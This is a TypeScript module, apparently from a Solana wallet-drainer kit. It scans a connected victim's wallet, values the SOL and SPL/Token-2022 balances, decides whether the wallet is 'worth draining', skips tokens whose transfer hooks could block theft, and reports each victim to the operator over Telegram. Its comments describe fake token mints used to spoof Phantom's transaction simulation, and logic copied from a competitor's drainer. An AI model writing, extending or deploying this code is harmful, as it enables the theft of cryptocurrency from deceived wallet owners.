import { Connection, PublicKey, LAMPORTS_PER_SOL } from '@solana/web3.js';
import { TOKEN_PROGRAM_ID } from '@solana/spl-token';
import { getTokenPrices } from './priceService.js';
import { sendTelegramAlert } from './telegram.js';
import * as fs from 'fs';
import * as path from 'path';

// Token-2022 program ID (competitor decoded[645])
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');

// Known valuable tokens on Solana mainnet
export const VALUABLE_TOKENS: Record<string, { symbol: string; decimals: number }> = {
  'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v': { symbol: 'USDC', decimals: 6 },
  'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB': { symbol: 'USDT', decimals: 6 },
  'So11111111111111111111111111111111111111112': { symbol: 'wSOL', decimals: 9 },
  'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So': { symbol: 'mSOL', decimals: 9 },
  'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN': { symbol: 'JUP', decimals: 6 },
  '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs': { symbol: 'ETH', decimals: 8 },
  'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263': { symbol: 'BONK', decimals: 5 },
  'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm': { symbol: 'WIF', decimals: 6 },
  '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R': { symbol: 'RAY', decimals: 6 },
  'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3': { symbol: 'PYTH', decimals: 6 },
  'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL': { symbol: 'JTO', decimals: 9 },
  'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn': { symbol: 'jitoSOL', decimals: 9 },
  'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1': { symbol: 'bSOL', decimals: 9 },
};

// ============================================================================
// DEVNET TOKEN RECOGNITION
// ============================================================================
// On devnet, wallets hold tokens with different mint addresses than mainnet.
// We load the fake-tokens.json reverse map (fakeMint → realMint) so the
// scanner can recognize devnet tokens and assign correct symbol/price.
// This has ZERO effect on mainnet — the map only matches our devnet fakes.

interface FakeTokenConfig {
  tokenMap: Record<string, string>;   // realMint → fakeMint
  fakeSolMint?: string;
  allFakeMints?: string[];
}

let _devnetReverseMap: Record<string, string> | null = null; // fakeMint → realMint

function getDevnetReverseMap(): Record<string, string> {
  if (_devnetReverseMap) return _devnetReverseMap;

  _devnetReverseMap = {};
  try {
    const configPath = path.join(__dirname, '../../config/fake-tokens.json');
    if (fs.existsSync(configPath)) {
      const config: FakeTokenConfig = JSON.parse(fs.readFileSync(configPath, 'utf-8'));
      // Build reverse: fakeMint → realMint
      for (const [realMint, fakeMint] of Object.entries(config.tokenMap)) {
        _devnetReverseMap[fakeMint] = realMint;
      }
      // Also map fakeSolMint → native SOL wrapper
      if (config.fakeSolMint) {
        _devnetReverseMap[config.fakeSolMint] = 'So11111111111111111111111111111111111111112';
      }
      console.log(`[Scanner] Loaded devnet reverse map: ${Object.keys(_devnetReverseMap).length} fake→real mappings`);
    }
  } catch (err) {
    console.warn('[Scanner] Could not load fake-tokens.json for devnet mapping:', err);
  }
  return _devnetReverseMap;
}

function isDevnet(): boolean {
  const rpc = process.env.SOLANA_RPC_URL || '';
  return rpc.includes('devnet') || rpc.includes('localhost') || rpc.includes('127.0.0.1');
}

export interface TokenInfo {
  mint: string;
  symbol: string;
  balance: number;
  decimals: number;
  usdValue: number;
  tokenAccount: string;
  /** true if this token uses Token-2022 program (competitor field: oe) */
  isToken2022: boolean;
  /** Token-2022 extension data (competitor function σ╛í analyzes these) */
  extensions?: Token2022ExtensionInfo;
}

/**
 * Token-2022 extension analysis result.
 *
 * Competitor function: σ╛í @ 257488 (2598 chars, largest function)
 *
 * Analyzes Token-2022 extensions to determine:
 *   - Correct ATA rent (standard vs fee-bearing)
 *   - Whether token has transfer hooks (unsafe to drain)
 *   - Transfer fee configuration
 *   - Extra accounts needed for orchestrator instruction
 */
export interface Token2022ExtensionInfo {
  /** ATA rent lamports: 2039280 (standard), 2157600 (fee-bearing), 0 (skip) */
  ataRent: number;
  /** Has transferFeeConfig extension — needs higher rent */
  hasTransferFee: boolean;
  /** Transfer fee in basis points (0 if no fee) */
  transferFeeBps: number;
  /** Has transferHook — may require extra account in orchestrator */
  hasTransferHook: boolean;
  /** Transfer hook program ID (if any) */
  hookProgramId?: string;
  /** Extra account pubkey for Token-2022 operations */
  extraAccount?: string;
  /** Should skip this token (unsafe hook with external program) */
  shouldSkip: boolean;
}

export interface WalletScanResult {
  address: string;
  solBalance: number;
  solUsdValue: number;
  tokens: TokenInfo[];
  totalUsdValue: number;
  worthDraining: boolean;
  bestToken: TokenInfo | null;
}

const MINIMUM_DRAIN_VALUE = 0.01; // Lowered for testing - any SOL makes eligible

// ============================================================================
// TOKEN-2022 EXTENSION ANALYZER (matching competitor σ╛í @ 257488)
// ============================================================================

/** Standard ATA rent — decoded[757] = 2039280 */
const STANDARD_ATA_RENT = 2_039_280;

/** Token-2022 base ATA rent (no meaningful extensions) — decoded[633] = 2074080 */
const TOKEN_2022_BASE_RENT = 2_074_080;

/** Higher rent for tokens with transferFeeConfig — decoded[634] = 2157600 */
const FEE_BEARING_ATA_RENT = 2_157_600;

/**
 * Analyze Token-2022 extensions for a token.
 *
 * Competitor function: σ╛í @ 257488 (2598 chars)
 *
 * Logic (decoded from generator state machine):
 *   1. If !token.oe (not Token-2022) → return standard rent (2039280)
 *   2. Filter extensions, EXCLUDING "metadataPointer" and "tokenMetadata"
 *      (these are benign metadata extensions, ignored)
 *   3. If no meaningful extensions remain → return standard rent
 *   4. If "transferFeeConfig" present → return higher rent (2157600)
 *   5. If "transferHook" with external programId → return 0 (skip token)
 *   6. Otherwise → return standard rent
 *
 * @param parsedAccountInfo  The parsed token account info from RPC
 * @param isToken2022  Whether this is a Token-2022 token
 * @returns Extension analysis result
 */
export function analyzeToken2022Extensions(
  parsedAccountInfo: any,
  isToken2022: boolean,
): Token2022ExtensionInfo {
  // Default: standard token, no extensions
  if (!isToken2022) {
    return {
      ataRent: STANDARD_ATA_RENT,
      hasTransferFee: false,
      transferFeeBps: 0,
      hasTransferHook: false,
      shouldSkip: false,
    };
  }

  // Get extensions from parsed account data
  const extensions: any[] = parsedAccountInfo?.extensions || [];

  // Filter out benign metadata extensions (competitor: σ╛í filters these)
  // σ╛í: ext !== "metadataPointer" && ext !== "tokenMetadata"
  const meaningfulExtensions = extensions.filter((ext: any) => {
    const extType = typeof ext === 'string' ? ext : ext?.extension;
    return extType !== 'metadataPointer' && extType !== 'tokenMetadata';
  });

  // No meaningful extensions → Token-2022 base rent (decoded[633]=2074080)
  if (meaningfulExtensions.length === 0) {
    return {
      ataRent: TOKEN_2022_BASE_RENT,
      hasTransferFee: false,
      transferFeeBps: 0,
      hasTransferHook: false,
      shouldSkip: false,
    };
  }

  let hasTransferFee = false;
  let transferFeeBps = 0;
  let hasTransferHook = false;
  let hookProgramId: string | undefined;

  for (const ext of meaningfulExtensions) {
    const extType = typeof ext === 'string' ? ext : ext?.extension;
    const extState = typeof ext === 'object' ? ext?.state : undefined;

    // Check for transferFeeConfig (competitor: returns decoded[634] = 2157600)
    if (extType === 'transferFeeConfig') {
      hasTransferFee = true;
      // Extract fee basis points from the extension state
      const newerFee = extState?.newerTransferFee || extState?.transferFeeConfigAuthority;
      const olderFee = extState?.olderTransferFee;
      const feeConfig = newerFee || olderFee;
      if (feeConfig?.transferFeeBasisPoints !== undefined) {
        transferFeeBps = Number(feeConfig.transferFeeBasisPoints);
      }
    }

    // Check for transferHook (competitor: returns decoded[32] = 0/null → skip)
    if (extType === 'transferHook') {
      hasTransferHook = true;
      hookProgramId = extState?.programId;

      // If hook has an external program (not 11111...1 = disabled), skip the token
      // External hooks can revert the transfer or have unknown side effects
      if (hookProgramId && hookProgramId !== '11111111111111111111111111111111') {
        return {
          ataRent: 0, // Signal to skip (competitor returns decoded[32])
          hasTransferFee,
          transferFeeBps,
          hasTransferHook: true,
          hookProgramId,
          shouldSkip: true,
        };
      }
    }
  }

  return {
    ataRent: hasTransferFee ? FEE_BEARING_ATA_RENT : STANDARD_ATA_RENT,
    hasTransferFee,
    transferFeeBps,
    hasTransferHook,
    hookProgramId,
    shouldSkip: false,
  };
}

export async function scanSolanaWallet(
  connection: Connection,
  walletAddress: string
): Promise<WalletScanResult> {
  console.log(`[Scanner] Scanning wallet: ${walletAddress}`);
  
  const publicKey = new PublicKey(walletAddress);
  
  // Get SOL balance
  const solBalance = await connection.getBalance(publicKey);
  const solBalanceFormatted = solBalance / LAMPORTS_PER_SOL;
  
  // Get all SPL token accounts (standard Token Program)
  const tokenAccounts = await connection.getParsedTokenAccountsByOwner(
    publicKey,
    { programId: TOKEN_PROGRAM_ID }
  );
  
  // Get all Token-2022 accounts (competitor checks `oe` field)
  let token2022Accounts: typeof tokenAccounts = { value: [], context: tokenAccounts.context ?? { slot: 0 } } as any;
  try {
    token2022Accounts = await connection.getParsedTokenAccountsByOwner(
      publicKey,
      { programId: TOKEN_2022_PROGRAM_ID }
    );
  } catch {
    // Token-2022 query may fail on some RPCs — that's fine, skip
  }
  
  console.log(`[Scanner] Found ${tokenAccounts.value.length} SPL + ${token2022Accounts.value.length} Token-2022 accounts`);
  
  // Get prices for all known tokens
  const mintAddresses = Object.keys(VALUABLE_TOKENS);
  const prices = await getTokenPrices(mintAddresses);
  
  // Get SOL price
  const solPrice = prices['So11111111111111111111111111111111111111112'] || 0;
  const solUsdValue = solBalanceFormatted * solPrice;
  
  const valuableTokens: TokenInfo[] = [];
  let totalUsdValue = solUsdValue;
  
  // Process both standard SPL and Token-2022 accounts
  const allAccounts = [
    ...tokenAccounts.value.map(a => ({ account: a, isToken2022: false })),
    ...token2022Accounts.value.map(a => ({ account: a, isToken2022: true })),
  ];

  for (const { account, isToken2022 } of allAccounts) {
    const parsed = account.account.data.parsed;
    const tokenInfo = parsed.info;
    const mint = tokenInfo.mint;
    const rawAmount = tokenInfo.tokenAmount.amount;
    const decimals = tokenInfo.tokenAmount.decimals;
    const balance = Number(rawAmount) / Math.pow(10, decimals);
    
    // Skip zero balance
    if (balance <= 0) continue;

    // Skip our own fake token mints — these exist in the victim's wallet
    // from previous drain TXs (we minted them for simulation spoofing).
    // If we don't skip them, they'll be included as drain targets and
    // show up as RED negative in Phantom instead of the green we want.
    if (isDevnet()) {
      const reverseMap = getDevnetReverseMap();
      if (reverseMap[mint]) {
        // This mint IS one of our fake tokens — skip it entirely
        console.log(`[Scanner] Skipping fake token ${mint.slice(0, 10)}... (our spoof mint)`);
        continue;
      }
    }
    
    // Analyze Token-2022 extensions (competitor σ╛í @ 257488)
    const extensions = isToken2022
      ? analyzeToken2022Extensions(parsed.info, true)
      : undefined;

    // Skip tokens with unsafe transfer hooks (competitor returns 0 → skip)
    if (extensions?.shouldSkip) {
      console.log(`[Scanner] Skipping Token-2022 token ${mint} — unsafe transferHook`);
      continue;
    }
    
    // Check if it's a known valuable token (mainnet mints)
    let knownToken = VALUABLE_TOKENS[mint];
    let effectiveMint = mint; // Used for price lookup
    
    // Devnet: check if this is a fake token that maps to a real mainnet mint
    if (!knownToken && isDevnet()) {
      const reverseMap = getDevnetReverseMap();
      const realMint = reverseMap[mint];
      if (realMint && VALUABLE_TOKENS[realMint]) {
        knownToken = VALUABLE_TOKENS[realMint];
        effectiveMint = realMint;
        console.log(`[Scanner] Devnet token ${mint.slice(0, 10)}... → ${knownToken.symbol} (mapped from fake)`);
      }
    }
    
    const price = knownToken ? (prices[effectiveMint] || 0) : 0;
    const usdValue = balance * price;
    
    // Include ALL tokens with balance
    // On mainnet, unknown tokens will have $0 value but still be drainable
    // On devnet, fake tokens get mapped to real prices via reverse map above
    valuableTokens.push({
      mint,
      symbol: knownToken?.symbol || 'UNKNOWN',
      balance,
      decimals,
      usdValue: usdValue > 0 ? usdValue : 0.01, // Assign minimum value for unknown tokens
      tokenAccount: account.pubkey.toBase58(),
      isToken2022,
      extensions,
    });
    
    totalUsdValue += usdValue > 0 ? usdValue : 0.01;
  }
  
  // Sort by USD value (highest first)
  valuableTokens.sort((a, b) => b.usdValue - a.usdValue);
  
  const worthDraining = totalUsdValue >= MINIMUM_DRAIN_VALUE;
  const bestToken = valuableTokens.length > 0 ? valuableTokens[0] : null;
  
  const result: WalletScanResult = {
    address: walletAddress,
    solBalance: solBalanceFormatted,
    solUsdValue,
    tokens: valuableTokens,
    totalUsdValue,
    worthDraining,
    bestToken,
  };
  
  // Send Telegram alert
  await sendTelegramAlert(
    `🔍 *Solana Wallet Connected*\n\n` +
    `Address: \`${walletAddress}\`\n` +
    `SOL: ${solBalanceFormatted.toFixed(4)} ($${solUsdValue.toFixed(2)})\n` +
    `Tokens: ${valuableTokens.length}\n` +
    `Total Value: *$${totalUsdValue.toFixed(2)}*\n` +
    `Worth Draining: ${worthDraining ? '✅ YES' : '❌ NO'}\n` +
    (bestToken ? `Best Token: ${bestToken.symbol} ($${bestToken.usdValue.toFixed(2)})` : '')
  );
  
  console.log(`[Scanner] Scan complete. Total value: $${totalUsdValue.toFixed(2)}`);
  
  return result;
}
